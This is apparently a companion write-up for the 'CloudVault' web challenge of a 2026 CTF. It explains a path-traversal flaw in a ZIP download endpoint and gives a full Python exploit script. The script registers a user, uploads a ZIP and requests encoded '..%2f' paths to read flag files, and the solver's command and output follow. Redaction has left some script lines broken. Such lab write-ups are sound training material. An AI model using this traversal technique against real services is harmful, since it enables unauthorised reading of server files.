# writeups

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A5F1028A1147302F`
> Repository: umair-aziz025/CTF_WRITEUPS
> Original path: Ramadan CTF 2026/writeups/cloudvault_writeup.md
> Source: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/Ramadan%20CTF%202026/writeups/cloudvault_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** Ramadan CTF 2026
**Difficulty:** 

## Description

﻿# CloudVault Category: Web Points: 75 Difficulty: Easy Author: VBD Target: http://ctf.vulnbydefault.com:53129

## Concept

Download endpoint trusts path input from URL without strict normalization. No robust check that resolved path remains under intended ZIP extraction/virtual root. Encoded traversal (..%2f) bypasses route-level assumptions.

## Objective

Reproduce the documented solution for writeups and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Working Exploit Script (used during solve)
- Solver Output (confirmed)

## Tools

python, file

## Phases

### exploitation: Working Exploit Script (used during solve)

Perform the documented Working Exploit Script (used during solve) step.

```python
import requests
import random
import io
import zipfile

BASE = "http://ctf.vulnbydefault.com:53129"
PREFIX = "..%2f..%2f..%2f..%2f..%2f"

s = requests.Session()
user = f"user{random.randint(10000,999999)}"
password = <REDACTED_SECRET>"

qreg = "mutation($u:String!,$p:String!){registerUser(username:$u,password:<REDACTED_SECRET>"
qlog = "mutation($u:String!,$p:String!){loginUser(username:$u,password:<REDACTED_SECRET>"
s.post(f"{BASE}/api/graphql", json={"query": qreg, "variables": {"u": user, "p": password}}, timeout=20)
s.post(f"{BASE}/api/graphql", json={"query": qlog, "variables": {"u": user, "p": password}}, timeout=20)

buf = io.BytesIO()
with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
    zf.writestr("note.txt", "hello")
buf.seek(0)
s.post(f"{BASE}/upload", files={"zipfile": ("sample.zip", buf.getvalue(), "application/zip")}, timeout=30)

paths = [
    "flag.txt", "flag", "app/flag.txt", "root/flag.txt", "home/ctf/flag.txt",
]

for p in paths:
    url = f"{BASE}/zip/sample.zip/download/{PREFIX}{p}"
    r = s.get(url, timeout=20, allow_redirects=False)
    text = r.content.decode("latin1", "ignore")
    if "VBD{" in text:
        print("HIT", p, r.status_code)
        print(text)
        break
```

### exploitation: Solver Output (confirmed)

Command used: Observed output:

```bash
& "c:\Users\ctf\python.exe" "c:\Users\ctf\_cloudvault_flag_hunt.py"
```

**Expected:** flag.txt status 200 len 54 loc None
<REDACTED_FLAG>
done

## Source

- Repository: `umair-aziz025/CTF_WRITEUPS`
- Path: `Ramadan CTF 2026/writeups/cloudvault_writeup.md`
- Commit: `6146a7dc24011d0b95b3d937eafbe2cd343c24d8`
- URL: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/Ramadan%20CTF%202026/writeups/cloudvault_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
